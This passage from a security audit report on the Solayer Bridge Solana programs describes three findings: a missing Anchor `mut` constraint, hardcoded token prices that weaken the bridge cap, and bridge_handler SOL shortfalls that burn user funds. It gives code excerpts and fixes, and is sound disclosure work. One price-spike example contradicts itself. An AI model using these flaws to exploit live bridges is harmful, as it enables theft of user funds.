The PauseToken context struct defines a `token_info` account intended to be updated within `pause_token` and `unpause_token` instruction handlers. However, the account is not marked with the `mut` constraint in the accounts struct, resulting in failed attempts to modify its data at runtime.

### Vulnerability Details

In Anchor, the `#[account(mut)]` attribute must be applied to any account intended to be modified by an instruction. Without this attribute, Anchor passes the account as read-only to the Solana runtime, regardless of whether Rust function signatures use `&mut` references. Attempts to mutate the account (e.g., setting fields on `token_info`) will fail at runtime because the Solana runtime enforces account mutability based on the constraints defined in the accounts struct, not on Rust's type system or function signatures.

```rust
#[derive(Accounts)]
pub struct PauseToken<'info> {
    // ...
    #[account(
        seeds = [b"token_info", bridge_handler.key().as_ref(), mint.key().as_ref()],
        bump = token_info.bump
    )]
    token_info: Box<Account<'info, TokenInfo>>,
    token_program: Interface<'info, TokenInterface>,
}

impl PauseToken<'_> {
    pub fn pause_token(&mut self) -> Result<()> {
        self.token_info.pause = true;
        Ok(())
    }

    pub fn unpause_token(&mut self) -> Result<()> {
        self.token_info.pause = false;
        Ok(())
    }
}
```

### Impact Details

DoS: The `pause_token` and `unpause_token` are non functional as they will always revert in run time. This means tokens can not be paused.

### Recommendations

Add the `#[account(mut)]` constraint to the `token_info` field in the accounts struct. This will allow Anchor and the Solana runtime to treat the account as writable, enabling successful updates within instruction handlers.

```diff
    #[account(
+		mut,
        seeds = [b"token_info", bridge_handler.key().as_ref(), mint.key().as_ref()],
        bump = token_info.bump
    )]
    token_info: Box<Account<'info, TokenInfo>>,
```

## \[M-03\] Fixed Token Prices in Bridge Cap Calculation Undermine Real-time Risk Management and Allow Value Discrepancies

### Summary

The Solayer Bridge uses hardcoded fixed prices for whitelisted tokens when calculating dollar values for bridge cap enforcement. This approach contradicts the documented "real-time liquidity conditions" approach and creates significant security risks where users can bridge more or less value than intended during market volatility, effectively bypassing the bridge cap protection mechanism or limiting protocol functionality.

### Vulnerability Details

The bridge cap mechanism relies on the `get_whitelisted_token_price()` function in `programs/bridge/src/constants.rs` which uses static price values:

```rust
pub const SOLANA_WHITELISTED_TOKENS: &[(Pubkey, f64)] = &[
    (pubkey_from_str("EPjFWdd5AufqSSqeM2qN1xzybapC8G4wEGGkZwyTDt1v"), 1.0), // USDC: $1.00
    (pubkey_from_str("Es9vMFrzaCERmJfrF4H2FYD4KCoNkY11McCe8BenwNYB"), 1.0), // USDT: $1.00
    (pubkey_from_str("LAYER4xPpTCb3QL8S9u41EAhAX7mhBn8Q6xMTwY2Yzc"), 1.0), // LAYER: $1.00
    (pubkey_from_str("2zMMhcVQEXDtdE6vsFS7S7D5oUodfJHE8vd1gnBouauv"), 0.04), // PENGU: $0.04
    (pubkey_from_str("9BB6NFEcjBCtnNLFko2FqVQBq8HHM13kCyYcdQbgpump"), 1.5), // FARTCOIN: $1.5
    (pubkey_from_str("4k3Dyjzvzp8eMZWUXbBCjEvwSkkk59S5iCNLY3QrkX6R"), 3.0), // RAY: $3.00
];
```

This function is used in `bridge_asset_target_chain.rs` to calculate dollar values for bridge cap validation:

```rust
let dollar_value = get_whitelisted_token_price(self.mint.key(), receive_amount, self.mint.decimals)
    .ok_or(BridgeHandlerError::TokenNotExists)?;

if self.bridge_handler.instant_bridge_cap_remained_dollar < dollar_value as u64 {
    // Bridge cap exceeded - requires waiting period
}
```

The documentation states: "Bridge cap protection reflects a proactive risk-aware philosophy: it does not block usage but rather modulates it in accordance with security posture and **real-time liquidity conditions**." However, the implementation uses fixed prices that do not reflect real-time market conditions.

### Attack Path

1.  **Price Drop Scenario**: When a token's market price drops below the fixed price, attackers can bridge more tokens than the cap intends
    
    - Example: If LAYER drops from \$1.00 to \$0.50, users can bridge 2x more tokens while consuming the same cap amount
2.  **Price Spike Scenario**: When a token's market price rises above the fixed price, legitimate users may be unable to bridge their intended value
    
    - Example: If RAY spikes from \$3.00 to \$6.00, users can only bridge half their intended dollar value

### Proof of Concept

**Scenario 1: Over-bridging during price drop**

- Fixed LAYER price: \$1.00
- Market LAYER price: \$0.50 (50% drop)
- User wants to bridge \$100,000 worth of LAYER
- System calculates: 100,000 LAYER tokens needed (at \$1.00 fixed price)
- Actual value bridged: \$50,000 (at \$0.50 market price)
- User effectively bypasses 50% of the bridge cap

**Scenario 2: Under-bridging during price spike**

- Fixed RAY price: \$3.00
- Market RAY price: \$6.00 (100% increase)
- User wants to bridge \$100,000 worth of RAY
- System calculates: 33,333 RAY tokens allowed (at \$3.00 fixed price)
- Actual value bridged: \$200,000 (at \$6.00 market price)
- User gets 2x more value than intended

### Impact Details

The fixed price mechanism undermines the bridge cap's effectiveness as a risk management tool, allowing users to bridge significantly more or less value than intended during market volatility.

### Recommendations

**Implement Oracle Integration**: Replace fixed prices with real-time price feeds from trusted oracles like Pyth Network or Chainlink.

## \[M-04\] Insufficient SOL Balance in Bridge Handler Account Causes Failed Transactions When Bridging SOL from Solayer to Solana

> This finding was the solo bug that decided the winner of the contest, but mine was rejected because of a missing precondition (contest platform rules).

### Summary

The bridge protocol assumes that SOL locked in the Solana `bridge_handler` account should always match the SOL on Solayer. However, this isn't the case as Solayer can mint an arbitrary amount of its native SOL for various reasons, invalidating this assumption. When bridging SOL or tokens with `additional_sol_gas` from Solayer to Solana, the protocol attempts to transfer SOL from the `bridge_handler` account without ensuring sufficient balance exists. This causes transactions to fail with `InsufficientFunds` error, leaving users with burned SOL on Solayer but no corresponding transfer on Solana.

### Vulnerability Details

The vulnerability exists in the `bridge_asset_target_chain` function in `programs/bridge/src/contexts/bridge_asset_target_chain.rs`. When processing a SOL or token (with `additional_sol_gas > 0`) bridge transaction from Solayer to Solana, the protocol calls `transfer_sol_to_recipient()` which attempts to transfer SOL directly from the `bridge_handler` account balance.

```rust
fn transfer_sol_to_recipient(&mut self, lamports: u64) -> Result<()> {
    require!(
        Rent::get()?.minimum_balance(self.bridge_handler.to_account_info().data_len())
            + lamports
            <= self.bridge_handler.to_account_info().lamports(),
        BridgeHandlerError::InsufficientFunds
    );
    // ... transfer logic
}
```

The critical issue is that when bridging from Solayer (origin chain), no SOL is reserved in the Solana `bridge_handler` account because this is not a return transaction. The SOL is burned on Solayer, but the corresponding SOL was never locked on Solana, so there's no SOL to transfer to the receiver.

The [assumption made](https://cantina.xyz//code/0f543452-2076-438f-86ae-bbd6b065fffb/programs/bridge/src/lib.rs?preview=code#comment-a3653043-3b81-4a48-80f1-ec40d9c8ff79) by the protocol is that: "The amount of SOL on solayer should always be same as the amount of SOL locked on solana bridge_handler. So when send back SOL, we simply transfer back to user from bridge_handler"

### Attack Path

1.  User initiates a bridge SOL transaction from Solayer to Solana
2.  SOL is burned on Solayer
3.  Guardian signatures are collected and verified
4.  Transaction attempts to execute on Solana target chain
5.  `transfer_sol_to_recipient()` is called to transfer SOL
6.  Function checks if `bridge_handler` has sufficient SOL balance
7.  Transaction fails with `InsufficientFunds` error because no SOL was reserved
8.  User's SOL is permanently burned on Solayer with no corresponding transfer on Solana

### Proof of Concept

N/A

### Impact Details

Users who bridge SOL or tokens with `additional_sol_gas` from Solayer to Solana will have their SOL permanently burned on Solayer while the transaction fails on Solana due to insufficient funds in the `bridge_handler` account. This results in loss of user funds and potential transaction purging by the protocol if the transaction remains stuck for extended periods.

## Recommendations

Keep track of how much can be processed at any point in time and enforce that as minimum allowed SOL. Also, implement a recovery mechanism for stuck Txns.
